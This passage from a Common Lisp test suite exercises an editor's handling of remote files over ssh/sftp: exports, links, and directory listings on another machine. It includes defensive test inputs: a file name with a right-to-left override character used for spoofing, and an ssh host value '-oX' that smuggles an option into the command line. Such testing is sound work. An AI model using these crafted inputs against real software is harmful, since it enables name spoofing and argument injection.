(define-test (remote-files shown-file-is-the-file-there)
  ;; the file a copy's buffer shows is the file there, as show-file-name says it; the copy only when asked for
  (with-copy-of-remote-file (buffer copy)
    (is equal "/ssh:box:/srv/notes.txt" (tuatara.defaults::shown-file buffer))
    (is equal (tuatara.io:native copy) (tuatara.defaults::shown-file buffer :copy t))))

(define-test (remote-files copy-in-no-git-repository)
  ;; git looks for no repository around the copy here, nor tells how to stage it, even inside one
  (with-copy-of-remote-file (buffer copy :repository t)
    (false (tuatara.git::git-top buffer))
    (false (search "stage" (tuatara.defaults::conflict-done-words buffer)))))

(define-test (remote-files sum-of-a-copy-named-as-such)
  ;; M-x sha256-sum in a copy's buffer says it sums the copy here of the file there, never naming the cache
  (with-copy-of-remote-file (buffer copy)
    (let ((words (tuatara.defaults::buffer-file-sum-name buffer)))
      (true (search "/ssh:box:/srv/notes.txt" words))
      (false (search (tuatara.io:native copy) words)))))

(define-test (remote-files snippet-names-the-file-there)
  ;; a snippet's $TM_FILEPATH and $TM_DIRECTORY in a copy's buffer are the file and its directory there
  (with-copy-of-remote-file (buffer copy)
    (is equal "/ssh:box:/srv/notes.txt" (tuatara.defaults::snippet-value "TM_FILEPATH" buffer nil))
    (is equal "/ssh:box:/srv/" (tuatara.defaults::snippet-value "TM_DIRECTORY" buffer nil))
    (is equal "notes.txt" (tuatara.defaults::snippet-value "TM_FILENAME" buffer nil))))

(define-test (remote-files stored-link-leads-there)
  ;; org-store-link in a copy's buffer keeps a link to the file there, which following opens there
  (with-copy-of-remote-file (buffer copy)
    (is equal "file:/ssh:box:/srv/notes.txt::first line" (tuatara.defaults::org-link-to-here buffer))))

(define-test (remote-files stored-link-to-a-note-there)
  ;; org-store-link in a note on another machine keeps a file link to it there, with its title, never a denote:
  ;; link, which would look for it among the notes here
  (with-copy-of-remote-file (buffer copy :name "20261129T120000--kea-count__birds.org")
    (is equal "file:/ssh:box:/srv/20261129T120000--kea-count__birds.org" (tuatara.defaults::org-link-to-here buffer))))

(define-test (remote-files export-of-a-copy-asks-where)
  ;; exporting a copy of a file there asks where to: a directory here, or beside the file on its machine; it is
  ;; made apart in the cache, never beside the copy, and what it makes is copied to the directory chosen
  (with-copy-of-remote-file (buffer copy :name "plan.org")
    (with-test-directory (here)
      (let ((answer "h"))
        (sb-int:encapsulate 'tuatara.command:read-key-choice 'answered
                            (lambda (function &rest arguments) (declare (ignore function arguments)) answer))
        (sb-int:encapsulate 'tuatara.defaults::read-directory-path 'answered
                            (lambda (function &rest arguments) (declare (ignore function arguments)) (namestring here)))
        (unwind-protect
             (progn
               (multiple-value-bind (source delivery) (tuatara.export::export-place buffer)
                 (is string= "plan.org" (tuatara.io:native-file-name source))
                 (false (string= (tuatara.io:parent-path source) (tuatara.io:parent-path (tuatara.io:native copy))))
                 (is string= (tuatara.io:native (namestring here)) delivery)
                 (let ((job (tuatara.export::make-note-export buffer (tuatara.buffer:buffer-text buffer) source :file
                                                            (first tuatara.export::*note-export-formats*)))
                       (made (tuatara.defaults::replaced-type source "html")))
                   (setf (tuatara.export::export-job-delivery job) delivery
                         (tuatara.export::export-job-of job) (tuatara.export::export-note-name buffer))
                   (alexandria:write-string-into-file "<p>plan</p>" made)
                   (tuatara.export::deliver-export job (list made))
                   (is string= "<p>plan</p>" (alexandria:read-file-into-string (merge-pathnames "plan.html" here)))
                   (true (search "copied to" (tuatara.export::delivered-words job)))
                   ;; the copy is marked as made of the file there, so the next export copies over it unasked
                   (true (tuatara.export::export-of-p (namestring (merge-pathnames "plan.html" here))
                                                      "/ssh:box:/srv/plan.org"))))
               (setf answer "t")
               (is string= "/ssh:box:/srv/" (nth-value 1 (tuatara.export::export-place buffer))))
          (sb-int:unencapsulate 'tuatara.command:read-key-choice 'answered)
          (sb-int:unencapsulate 'tuatara.defaults::read-directory-path 'answered))))))

(define-test (remote-files export-of-a-copy-asks-before-writing-over)
  ;; the export of a copy of a file there, copied to a directory here, asks before it is copied over a file there
  ;; that no export of the note made; sent beside the file there under another name, it asks too
  (with-copy-of-remote-file (buffer copy :name "plan.org")
    (with-test-directory (here)
      (let ((asked '()))
        (sb-int:encapsulate 'tuatara.command:yes-or-no-p* 'asked
                            (lambda (function prompt &rest arguments)
                              (declare (ignore function arguments))
                              (push prompt asked)
                              nil))
        (unwind-protect
             (let ((delivery (tuatara.io:native (namestring here))))
               (true (tuatara.export::export-target-allowed-p buffer '("html") :delivery delivery))
               (alexandria:write-string-into-file "theirs" (merge-pathnames "plan.html" here))
               (false (tuatara.export::export-target-allowed-p buffer '("html") :delivery delivery))
               (is = 1 (length asked))
               ;; a mark copied there with another file does not count; the file's own mark does
               (let ((there (namestring (merge-pathnames "plan.html" here)))
                     (other (namestring (merge-pathnames "other.html" here)))
                     (of (tuatara.export::export-note-name buffer)))
                 (alexandria:write-string-into-file "other" other)
                 (true (tuatara.io:set-path-xattr there tuatara.export::*export-of-mark*
                                                  (tuatara.export::export-mark other of)))
                 (false (tuatara.export::export-target-allowed-p buffer '("html") :delivery delivery))
                 (is = 2 (length asked))
                 (true (tuatara.io:set-path-xattr there tuatara.export::*export-of-mark*
                                                  (tuatara.export::export-mark there of)))
                 (true (tuatara.export::export-target-allowed-p buffer '("html") :delivery delivery))
                 (is = 2 (length asked))
                 (setf asked (rest asked)))
               (true (tuatara.export::export-target-allowed-p buffer '("html") :delivery "/ssh:box:/srv/"))
               (tuatara.buffer:buffer-insert buffer 0 (format nil "#+export_file_name: report~%"))
               (false (tuatara.export::export-target-allowed-p buffer '("html") :delivery "/ssh:box:/srv/"))
               (is = 2 (length asked))
               (true (search "/ssh:box:/srv/report.html" (first asked))))
          (sb-int:unencapsulate 'tuatara.command:yes-or-no-p* 'asked))))))

(define-test (remote-files export-of-a-copy-asks-before-writing-elsewhere-here)
  ;; a note from another machine whose #+EXPORT_FILE_NAME names a file elsewhere here is asked about before it is
  ;; written there, and never written in an evidence directory; refused, the directory made for it is taken away
  (with-copy-of-remote-file (buffer copy :name "plan.org")
    (with-test-directory (here)
      (let ((asked 0) (evidence tuatara-user:*evidence-directories*)
            (elsewhere (merge-pathnames "thesis/thesis.tex" here)))
        (ensure-directories-exist elsewhere)
        (alexandria:write-string-into-file "my thesis" elsewhere)
        (sb-int:encapsulate 'tuatara.command:read-key-choice 'answered
                            (lambda (function &rest arguments) (declare (ignore function arguments)) "t"))
        (sb-int:encapsulate 'tuatara.command:yes-or-no-p* 'asked
                            (lambda (function &rest arguments) (declare (ignore function arguments)) (incf asked) nil))
        (unwind-protect
             (progn
               (tuatara.buffer:buffer-insert buffer 0 (format nil "#+export_file_name: ~a~%"
                                                              (namestring (merge-pathnames "thesis/thesis" here))))
               (multiple-value-bind (source delivery) (tuatara.export::export-place buffer)
                 (true (tuatara.export::export-target-refused-p buffer '("tex" "pdf") nil source delivery))
                 (is = 1 asked)
                 (false (probe-file (tuatara.io:parent-path source))))
               (setf tuatara-user:*evidence-directories* (list (namestring (merge-pathnames "thesis/" here))))
               (multiple-value-bind (source delivery) (tuatara.export::export-place buffer)
                 (false (tuatara.export::export-target-allowed-p buffer '("tex" "pdf") :source source
                                                                                      :delivery delivery))
                 (tuatara.export::delete-private-directory (tuatara.io:parent-path source)))
               (is = 1 asked)
               (is string= "my thesis" (alexandria:read-file-into-string elsewhere)))
          (setf tuatara-user:*evidence-directories* evidence)
          (sb-int:unencapsulate 'tuatara.command:yes-or-no-p* 'asked)
          (sb-int:unencapsulate 'tuatara.command:read-key-choice 'answered))))))

(define-test (remote-files export-question-quit-leaves-no-directory)
  ;; C-g at the question about a remote note's export takes away the directory made for it in the cache
  (with-copy-of-remote-file (buffer copy :name "plan.org")
    (sb-int:encapsulate 'tuatara.command:read-key-choice 'answered
                        (lambda (function &rest arguments) (declare (ignore function arguments)) "t"))
    (sb-int:encapsulate 'tuatara.command:yes-or-no-p* 'quit
                        (lambda (function &rest arguments) (declare (ignore function arguments))
                          (error 'tuatara.runtime:quit)))
    (unwind-protect
         (progn
           (tuatara.buffer:buffer-insert buffer 0 (format nil "#+export_file_name: /elsewhere/plan~%"))
           (multiple-value-bind (source delivery) (tuatara.export::export-place buffer)
             (fail (tuatara.export::export-target-refused-p buffer '("tex" "pdf") nil source delivery)
                   'tuatara.runtime:quit)
             (false (probe-file (tuatara.io:parent-path source)))))
      (sb-int:unencapsulate 'tuatara.command:yes-or-no-p* 'quit)
      (sb-int:unencapsulate 'tuatara.command:read-key-choice 'answered))))

(define-test (remote-files latex-export-of-a-copy-sends-back-only-the-pdf)
  ;; a LaTeX file there is copied for its export only once its save is done, and only the PDF goes back: never the
  ;; LaTeX file, which would be sent over the file it was copied from
  (with-copy-of-remote-file (buffer copy :name "plan.tex")
    (sb-int:encapsulate 'tuatara.command:read-key-choice 'answered
                        (lambda (function &rest arguments) (declare (ignore function arguments)) "t"))
    (unwind-protect
         (multiple-value-bind (source delivery from) (tuatara.export::export-place buffer)
           (false (tuatara.io:path-stamp source))
           (is string= (tuatara.io:native copy) from)
           (is string= "/ssh:box:/srv/" delivery)
           (let ((job (tuatara.export::make-pdf-export buffer source :latex :file nil nil nil)))
             (setf (tuatara.export::pdf-export-tex job) source
                   (tuatara.export::pdf-export-pdf job) (tuatara.defaults::replaced-type source "pdf"))
             (is equal (list (tuatara.defaults::replaced-type source "pdf")) (tuatara.export::pdf-export-made job))))
      (sb-int:unencapsulate 'tuatara.command:read-key-choice 'answered))))

(define-test (remote-files clock-in-a-copy-stops-with-it)
  ;; a clock held in a copy's buffer keeps no path of the copy to open again on its own once that buffer goes
  (with-copy-of-remote-file (buffer copy :name "tasks.org")
    (let ((clock (tuatara.defaults::make-org-clock :started 0 :task "a task")))
      (tuatara.defaults::org-clock-hold clock buffer 0)
      (false (tuatara.defaults::org-clock-path clock)))))

;;; Directories listed with rimu

(defun remote-rimu-buffer ()
  "The rimu list of a directory on another machine shown last, or NIL."
  (find-if (lambda (buffer)
             (and (tuatara.defaults::rimu-list-p buffer)
                  (tuatara.defaults::remote-rimu-source-p (tuatara.defaults::rimu-source buffer))))
           tuatara.buffer:*buffers*))

(defun remote-list-read ()
  "True once a rimu list of a directory on another machine shows what was read."
  (let ((list (remote-rimu-buffer)))
    (and list (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-listing) t)))

(defun kill-remote-lists ()
  "Kill every rimu list of a directory on another machine."
  (loop for buffer = (remote-rimu-buffer) while buffer do (tuatara.buffer:kill-buffer buffer)))

(define-test (remote-files directory-listed-with-rimu)
  ;; C-x C-f on a directory there lists it with rimu: its entries, a link with where it leads, a name that would not
  ;; show as it is shown escaped; no preview, and the commands working on files here refused
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (alexandria:write-string-into-file "x" (concatenate 'string there "alpha.txt"))
          (alexandria:write-string-into-file "x"
                                             (concatenate 'string there (format nil "evil~cname" (code-char #x202E))))
          (ensure-directories-exist (merge-pathnames "sub/" dir))
          (sb-posix:symlink "alpha.txt" (concatenate 'string there "link"))
          (unwind-protect
               (let ((f (remote-session (format nil "C-x C-f C-a C-k ~a C-j"
                                                ;; the name as typed, without the / completion would add
                                                (typed-keys (concatenate 'string "/ssh:box:"
                                                                         (string-right-trim "/" there))))
                                        (list :until #'remote-list-read))))
                 (true (tuatara.frontend.fake:fake-frame-showing f "alpha.txt"))
                 (true (tuatara.frontend.fake:fake-frame-showing f "<202E>") "the hiding character shown by its code")
                 (let* ((list (remote-rimu-buffer))
                        (entries (tuatara.defaults::rimu-listing-entries
                                  (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-listing)))
                        (link (find "link" entries :key #'tuatara.io:listed-name :test #'string=)))
                   (true list)
                   (is string= (format nil "/ssh:box:~a" there) (tuatara.defaults::rimu-list-directory list))
                   (false (tuatara.defaults::list-preview-p list))
                   (is eq :regular (tuatara.defaults::rimu-leads-to link))
                   (is string= "alpha.txt" (tuatara.io:listed-target link))
                   (true (search "works on files here"
                                 (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-symlink list)))
                   (true (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-find list))
                   (false (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-copy list))))
            (kill-remote-lists))))))

(define-test (remote-files rimu-goes-to-a-path-there)
  ;; g p in a list of a directory there takes a name typed alone from that directory, and a path there typed
  ;; whole lists that directory, neither looked for on the disk here
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (flet ((listed (directory)
                   (lambda ()
                     (find-if (lambda (buffer)
                                (and (tuatara.defaults::rimu-list-p buffer)
                                     (equal directory (tuatara.defaults::rimu-list-directory buffer))
                                     (tuatara.buffer:buffer-local buffer 'tuatara.defaults::rimu-listing)))
                              tuatara.buffer:*buffers*))))
            (ensure-directories-exist (merge-pathnames "sub/" dir))
            (ensure-directories-exist (merge-pathnames "other/" dir))
            (unwind-protect
                 (let ((sub (format nil "/ssh:box:~asub/" there))
                       (other (format nil "/ssh:box:~aother/" there)))
                   (remote-session (format nil "C-x C-f C-a C-k ~a C-j" (typed-keys (concatenate 'string "/ssh:box:"
                                                                                                  there)))
                                   (list :until #'remote-list-read)
                                   "g p s u b C-j" (list :until (listed sub))
                                   (format nil "g p ~a C-j" (typed-keys other)) (list :until (listed other)))
                   (true (funcall (listed sub)))
                   (true (funcall (listed other))))
              (kill-remote-lists)))))))

(defun remote-list-of (directory)
  "A function true once a rimu list of DIRECTORY shows what was read."
  (lambda ()
    (find-if (lambda (buffer)
               (and (tuatara.defaults::rimu-list-p buffer)
                    (equal directory (tuatara.defaults::rimu-list-directory buffer))
                    (tuatara.buffer:buffer-local buffer 'tuatara.defaults::rimu-listing)))
             tuatara.buffer:*buffers*)))

(define-test (remote-files path-typed-from-a-directory)
  ;; a path typed is on the machine of the directory it is typed for, unless it names its own
  (flet ((place (path directory)
           (tuatara.io:native (tuatara.defaults::place-from path directory))))
    (loop for (path directory place) in '(("/etc/hosts" "/ssh:box:/srv/" "/ssh:box:/etc/hosts")
                                          ("~/x" "/ssh:box:/srv/" "/ssh:box:~/x")
                                          ("~" "/ssh:me@box:/srv/" "/ssh:me@box:~")
                                          ("~x" "/ssh:box:/srv/" "/ssh:box:/srv/~x")
                                          ("a/b" "/ssh:box:/srv/" "/ssh:box:/srv/a/b")
                                          ("a" "/ssh:box:" "/ssh:box:a")
                                          ("" "/ssh:box:/srv/" "/ssh:box:/srv/")
                                          ("/ssh:other:/etc" "/ssh:box:/srv/" "/ssh:other:/etc")
                                          ("/ssh:other:/etc" "/srv/" "/ssh:other:/etc")
                                          ("/etc/hosts" "/srv/" "/etc/hosts")
                                          ("a" "/srv/" "/srv/a")
                                          ("" "/srv/" "/srv/"))
          do (is string= place (place path directory) "~s from ~a" path directory))
    (is string= (tuatara.io:native (tuatara.io:expand-path "./")) (place "" nil))
    (is string= (tuatara.io:native (tuatara.io:expand-path "~/x")) (place "~/x" "/srv/"))))

(defun remote-list-on (directory name)
  "A function true once the selected window shows the rimu list of DIRECTORY,
read, with point on the entry NAME, or with NAME NIL on any."
  (lambda ()
    (let ((list (funcall (remote-list-of directory))))
      (and list (eq list (session-buffer tuatara.command:*editor*))
           (or (null name)
               (let ((entry (tuatara.defaults::list-entry-at list (tuatara.buffer:buffer-point list))))
                 (and entry (string= name (tuatara.io:listed-name entry)))))))))

(defun list-there-keys (directory)
  "The step of REMOTE-SESSION listing DIRECTORY, a name on another machine."
  (format nil "C-x C-f C-a C-k ~a C-j" (typed-keys directory)))

(defun goto-path-keys (path)
  "The keys going to PATH, taken as typed, from a rimu list."
  (format nil "g p ~a C-j" (typed-keys path)))

(defmacro with-lists-there ((there top) &body body)
  "Run BODY with a stand-in for another machine, THERE its test directory and
TOP the name of that on the machine box, holding sub/inner.txt, .hidden, plain.txt
and links to a directory, to a file and to nothing; its lists killed after."
  (let ((dir (gensym)) (log (gensym)))
    `(if (null (sftp-server-program))
         (skip "no sftp-server here" (true nil))
         (with-stand-in-sftp (,dir ,log)
           (let* ((,there (namestring ,dir)) (,top (concatenate 'string "/ssh:box:" ,there)))
             (put-file (ensure-directories-exist (merge-pathnames "sub/inner.txt" ,dir)) "x")
             (put-file (merge-pathnames ".hidden" ,dir) "x")
             (put-file (merge-pathnames "plain.txt" ,dir) "x")
             (loop for (to name) in '(("sub" "to-sub") ("sub/inner.txt" "to-inner") ("nowhere" "to-nothing"))
                   do (sb-posix:symlink to (concatenate 'string ,there name)))
             (unwind-protect (progn ,@body)
               (kill-remote-lists)
               (rimu-forget)))))))

(define-test (remote-files rimu-path-there-lands-in-a-directory-or-on-a-file)
  ;; g p in a list there: a path from the root, from the home there and from the list's directory, each a directory
  ;; listed or a file listed in its directory, point on it and not opened, links to either too
  (with-lists-there (there top)
    (let* ((home (tuatara.io:slash-ended (tuatara.defaults::remote-real-path "box" "")))
           (own (concatenate 'string "in-home-" (tuatara.io:native-file-name there)))
           (in-home (concatenate 'string home own)))
      (put-file in-home "x")
      (unwind-protect
           (loop for (typed directory name) in `((,(concatenate 'string there "sub") "sub/" nil)
                                                 (,(concatenate 'string there "sub/") "sub/" nil)
                                                 (,(concatenate 'string there "sub/inner.txt") "sub/" "inner.txt")
                                                 (,(concatenate 'string there "sub/inner.txt/") "sub/" "inner.txt")
                                                 (,(concatenate 'string there "sub/../plain.txt") "" "plain.txt")
                                                 ("plain.txt" "" "plain.txt")
                                                 ("sub/inner.txt" "sub/" "inner.txt")
                                                 (".hidden" "" ".hidden")
                                                 ("to-sub" "to-sub/" nil)
                                                 ("to-inner" "" "to-inner")
                                                 (,(concatenate 'string "~/" own) :home ,own)
                                                 ("~/" :home nil)
                                                 ("~" :home nil)
                                                 ("/" :root nil))
                 for lands = (case directory
                               (:home (concatenate 'string "/ssh:box:" home))
                               (:root "/ssh:box:/")
                               (t (concatenate 'string top directory)))
                 do (kill-remote-lists)
                    (let ((landed nil))
                      (remote-session (list-there-keys top) (list :until (remote-list-on top nil))
                                      (goto-path-keys typed)
                                      (list :until (lambda () (setf landed (funcall (remote-list-on lands name)))) 10))
                      (true landed "~a lands in ~a~@[ on ~a~]" typed lands name)
                      (false (remote-buffer-of (concatenate 'string top "plain.txt")) "nothing is opened")))
        (delete-file in-home)))))

(define-test (remote-files rimu-path-names-its-own-machine)
  ;; a path /ssh:HOST:/path is on the machine it names, a file listed in its directory, from a list here and from one
  ;; of another machine
  (with-lists-there (there top)
    (let ((other (concatenate 'string "/ssh:other:" there)))
      (dolist (from (list there top))
        (kill-remote-lists)
        (let ((landed nil))
          (remote-session (list-there-keys from) (list :until (remote-list-on from nil))
                          (goto-path-keys (concatenate 'string other "plain.txt"))
                          (list :until (lambda () (setf landed (funcall (remote-list-on other "plain.txt")))) 10))
          (true landed "from ~a" from))))))

(define-test (remote-files rimu-path-that-names-nothing-there)
  ;; a path that names nothing there, or a link that leads nowhere, is said and the list stays, from a list here too;
  ;; what would not show as it is in the name typed is written out
  (with-lists-there (there top)
    (dolist (from (list there top))
      (dolist (name (list "nothing-here" "to-nothing" (format nil "odd~cname" (code-char #x202E))))
        (let ((stays nil))
          (let ((said (session-messages (list-there-keys from) (list :until (remote-list-on from nil))
                                        (goto-path-keys (concatenate 'string top name))
                                        (list :until (lambda () (search "nothing is there" (messages-since-step))) 10)
                                        (lambda () (setf stays (funcall (remote-list-on from nil)))))))
            (true (search "nothing is there" said) "~a from ~a: ~a" name from said)
            (false (find (code-char #x202E) said))
            (true stays)))))))

(define-test (remote-files rimu-path-on-a-machine-that-does-not-answer)
  ;; a machine that cannot be reached, and one ssh cannot be given, are said with why, and the list stays
  (with-stand-in-sftp (dir log :before "echo 'connect to host box port 22: Connection refused' >> \"$own\"; exit 255")
    (let ((here (namestring dir)))
      (unwind-protect
           (loop for (path words) in '(("/ssh:box:/etc/hosts" "Connection refused") ("/ssh:-oX:/etc" "-oX"))
                 do (let* ((stays nil)
                           (said (session-messages (list-there-keys here) (list :until (remote-list-on here nil))
                                                   (goto-path-keys path)
                                                   (list :until (lambda () (search words (messages-since-step))) 20)
                                                   (lambda () (setf stays (funcall (remote-list-on here nil)))))))
                      (true (search words said) "~a: ~a" path said)
                      (true stays)
                      (false (remote-rimu-buffer))))
        (rimu-forget)))))

(define-test (remote-files rimu-path-there-completed-from-there)
  ;; the entries offered are those of the machine, asked for by its name: of the list's directory while nothing is
  ;; typed, of / and ~/ there; the question names the machine
  (with-lists-there (there top)
    (let ((asked '()) (f nil))
      (sb-int:encapsulate 'tuatara.defaults::directory-candidates 'seen
                          (lambda (function expanded &rest arguments)
                            (push (tuatara.io:native expanded) asked)
                            (apply function expanded arguments)))
      (unwind-protect
           (setf f (remote-session (list-there-keys top) (list :until (remote-list-on top nil))
                                   (lambda () (setf asked '()))
                                   "g p"
                                   (list :until (lambda ()
                                                  (tuatara.frontend.fake:fake-frame-showing
                                                   (tuatara.command:editor-frontend tuatara.command:*editor*)
                                                   "to-inner"))
                                         10)
                                   "~ /" (list :wait 0.2) "C-a C-k /" (list :wait 0.2) "C-g"))
        (sb-int:unencapsulate 'tuatara.defaults::directory-candidates 'seen))
      (is equal (list top "/ssh:box:~/" "/ssh:box:/") (remove-duplicates (reverse asked) :test #'string= :from-end t))
      (true (tuatara.frontend.fake:fake-frame-showing f "Go to path on box: "))
      ;; an entry chosen is gone to
      (let ((landed nil))
        (remote-session (list-there-keys top) (list :until (remote-list-on top nil))
                        "g p p l a i n" (list :wait 0.3) "RET"
                        (list :until (lambda () (setf landed (funcall (remote-list-on top "plain.txt")))) 10))
        (true landed)))))

(define-test (remote-files rimu-path-from-a-safe-list-there)
  ;; a list opened safely opens the next safely
  (with-lists-there (there top)
    (let ((sub (concatenate 'string top "sub/")))
      (remote-session (list-there-keys top) (list :until (remote-list-on top nil))
                      (lambda () (setf (tuatara.io:safe-visit-p (remote-rimu-buffer)) t))
                      (goto-path-keys "sub/inner.txt") (list :until (remote-list-on sub "inner.txt") 10))
      (let ((list (funcall (remote-list-of sub))))
        (true list)
        (true (and list (tuatara.io:safe-visit-p list)))))))

(defun call-with-answers-held (path function)
  "Call FUNCTION with a function that lets the server's answers about PATH
come; until it is called whoever asks what PATH is waits, or is stopped."
  (let ((free nil))
    (sb-int:encapsulate 'tuatara.defaults::remote-attributes 'held
                        (lambda (inner host asked &rest arguments)
                          (when (string= asked path)
                            (loop until free do (tuatara.runtime:job-check-stop) (sleep 0.01)))
                          (apply inner host asked arguments)))
    (unwind-protect (funcall function (lambda () (setf free t)))
      (setf free t)
      (sb-int:unencapsulate 'tuatara.defaults::remote-attributes 'held))))

(define-test (remote-files rimu-path-there-late-or-given-up)
  ;; while the machine has not answered, keys are; C-g gives the place up; another place asked for since is the one
  ;; gone to; a window that shows something else by the time of the answer is left so
  (with-lists-there (there top)
    (let ((sub (concatenate 'string top "sub/")) (slow (concatenate 'string there "sub")))
      (flet ((looking-p () (tuatara.runtime:jobs-of (funcall (remote-list-of top)) :running t))
             (current () (tuatara.buffer:buffer-name (session-buffer tuatara.command:*editor*))))
        (macrolet ((held ((release) &body steps)
                     `(progn
                        (kill-remote-lists)
                        (call-with-answers-held
                         slow
                         (lambda (,release)
                           (session-messages (list-there-keys top) (list :until (remote-list-on top nil))
                                             (goto-path-keys slow) (list :until #'looking-p 10)
                                             ,@steps))))))
          ;; C-g
          (let ((said (held (release)
                        "C-g" (list :until (lambda () (not (looking-p))) 10) release (list :wait 0.3)
                        (lambda () (true (funcall (remote-list-on top nil)))))))
            (false (funcall (remote-list-of sub)))
            (false (search "not done" said)))
          ;; another place asked for since
          (held (release)
            (goto-path-keys "plain.txt") (list :until (remote-list-on top "plain.txt") 10)
            release (list :wait 0.3)
            (lambda () (true (funcall (remote-list-on top "plain.txt")))))
          (false (funcall (remote-list-of sub)))
          ;; gone on to another buffer, the keys answered meanwhile
          (let ((said (held (release)
                        "C-x b * M e s s a g e s * RET" (lambda () (is string= "*Messages*" (current)))
                        release
                        (list :until (lambda () (search "went on to something else" (messages-since-step))) 10)
                        (lambda () (is string= "*Messages*" (current))))))
            (true (search "went on to something else" said)))
          (false (funcall (remote-list-of sub)))
          ;; answered late, the window as it was
          (held (release) release (list :until (remote-list-on sub nil) 10))
          (true (funcall (remote-list-of sub))))))))

(defun window-lists ()
  "The names of the buffers the windows of the frame show."
  (mapcar (lambda (window) (tuatara.buffer:buffer-name (tuatara.display:window-buffer window)))
          (tuatara.defaults::frames-windows)))

(define-test (remote-files rimu-path-there-left-by-other-ways)
  ;; the list gone into another directory, or another path asked for from it that is on this computer: a late answer
  ;; moves nothing and says nothing; another window selected: said, neither window moved
  (with-lists-there (there top)
    (put-file (ensure-directories-exist (concatenate 'string there "aside/x.txt")) "x")
    (let ((aside (concatenate 'string top "aside/")) (sub (concatenate 'string top "sub/"))
          (slow (concatenate 'string there "sub")))
      (labels ((looking-p () (find-if (lambda (job) (search "looking for" (tuatara.runtime:job-told job)))
                                      tuatara.runtime:*jobs*))
               (said-late (from typed &rest steps)
                 (kill-remote-lists)
                 (call-with-answers-held
                  slow
                  (lambda (release)
                    (apply #'session-messages (list-there-keys from) (list :until (remote-list-on from nil))
                           (goto-path-keys typed) (list :until #'looking-p 10)
                           (substitute release :release steps))))))
        (let ((said (said-late top slow "RET" (list :until (remote-list-on aside nil) 10)
                               :release (list :until (lambda () (not (looking-p))) 10) (list :wait 0.3)
                               (lambda () (true (funcall (remote-list-on aside nil)) "the list stays where it went")))))
          (false (search "not listed" said)))
        (false (funcall (remote-list-of sub)))
        (let ((said (said-late there (concatenate 'string "/ssh:box:" slow)
                               (goto-path-keys (concatenate 'string there "aside/x.txt"))
                               (list :until (remote-list-on (concatenate 'string there "aside/") "x.txt") 10)
                               :release (list :until (lambda () (not (looking-p))) 10) (list :wait 0.3)
                               (lambda ()
                                 (true (funcall (remote-list-on (concatenate 'string there "aside/") "x.txt")))))))
          (false (search "not listed" said)))
        (false (funcall (remote-list-of sub)))
        (let* ((before nil)
               (said (said-late top slow "C-x 2 C-x o" (lambda () (setf before (window-lists)))
                                :release
                                (list :until (lambda () (search "went on to something else" (messages-since-step))) 10)
                                (lambda ()
                                  (is = 2 (length before))
                                  (is equal before (window-lists))))))
          (true (search "went on to something else" said)))
        (false (funcall (remote-list-of sub)))))))

(defun play-steps (keys)
  "The steps of REMOTE-SESSION that play KEYS, as recorded, a prefix argument
before the key that plays them when KEYS is a list (KEYS ARGUMENT)."
  (destructuring-bind (keys &optional argument) (if (listp keys) keys (list keys))
    (list (lambda ()
            (tuatara-user:define-recorded-keys 'tuatara-user::test-recorded-there keys)
            (tuatara-user:bind-key "C-c y" 'tuatara-user::test-recorded-there))
          (format nil "~@[C-u ~{~a ~}~]C-c y" (and argument (coerce (format nil "~d" argument) 'list))))))

(defun marked-names (directory)
  "The names marked in the rimu list of DIRECTORY there is, in order; NIL for no list."
  (let ((list (find-if (lambda (buffer)
                         (and (tuatara.defaults::rimu-list-p buffer)
                              (equal directory (tuatara.defaults::rimu-list-directory buffer))))
                       tuatara.buffer:*buffers*)))
    (when list
      (let ((marks (tuatara.defaults::rimu-marks-here list)))
        (sort (loop for key being the hash-keys of (or marks (make-hash-table))
                    collect (tuatara.io:native-file-name key))
              #'string<)))))

(defun call-with-listings-held (function)
  "Call FUNCTION with a function of the path of a directory on the server, whose
listing whoever reads it then waits for, until that is called with another or
with NIL."
  (let ((held nil))
    (flet ((bare (path) (string-right-trim "/" path)))
      (sb-int:encapsulate 'tuatara.defaults::remote-listing 'held
                          (lambda (inner host asked &rest arguments)
                            (loop while (and held (string= (bare asked) (bare held))) do (sleep 0.01))
                            (apply inner host asked arguments)))
      (unwind-protect (funcall function (lambda (path) (setf held path)))
        (setf held nil)
        (sb-int:unencapsulate 'tuatara.defaults::remote-listing 'held)))))

(defun said-now ()
  "What the echo area of the running editor says, or the empty string."
  (or (tuatara.command:editor-message tuatara.command:*editor*) ""))

(define-test (remote-files recorded-keys-act-in-the-place-gone-to)
  ;; the keys after g p, RET, h, g l and g h in a play act in the list gone to, on the file gone to, never in the list
  ;; left; a key that marks nothing too, and so in each of many plays
  (with-lists-there (there top)
    (put-file (concatenate 'string there "sub/a.txt") "x")
    (put-file (ensure-directories-exist (concatenate 'string there "aside/x.txt")) "x")
    (let ((sub (concatenate 'string top "sub/")) (aside (concatenate 'string top "aside/"))
          ;; a busy computer is no reason to stop here
          (tuatara.defaults::*save-wait* 10))
      (flet ((played (keys)
               (kill-remote-lists)
               (let ((said nil))
                 (apply #'remote-session
                        (append (list (list-there-keys top) (list :until (remote-list-on top nil)))
                                (play-steps keys) (list (lambda () (setf said (said-now))))))
                 (false (search "stopped" said) "~s: ~a" keys said))))
        (played (format nil "~a d" (goto-path-keys "sub")))
        (is equal '("a.txt") (marked-names sub))
        (is equal '() (marked-names top))
        ;; the list of sub is there already, point elsewhere in it
        (played (format nil "~a ~a ~a d" (goto-path-keys "sub") (goto-path-keys (concatenate 'string there "plain.txt"))
                        (goto-path-keys (concatenate 'string there "sub/inner.txt"))))
        (is equal '("inner.txt") (marked-names sub))
        (is equal '() (marked-names top))
        (played (format nil "~a H" (goto-path-keys "sub")))
        (true (tuatara.buffer:buffer-local (funcall (remote-list-of sub)) 'tuatara.defaults::rimu-dotfiles))
        ;; into aside, the first entry, back out and in again
        (played "RET d")
        (is equal '("x.txt") (marked-names aside))
        (played "RET h d")
        (is equal '("aside") (marked-names top))
        (played "RET h g l d")
        (is equal '("x.txt") (marked-names aside))
        (is equal '() (marked-names top))
        (played (list (format nil "~a d ~a d" (goto-path-keys (concatenate 'string there "sub/inner.txt"))
                              (goto-path-keys (concatenate 'string there "aside")))
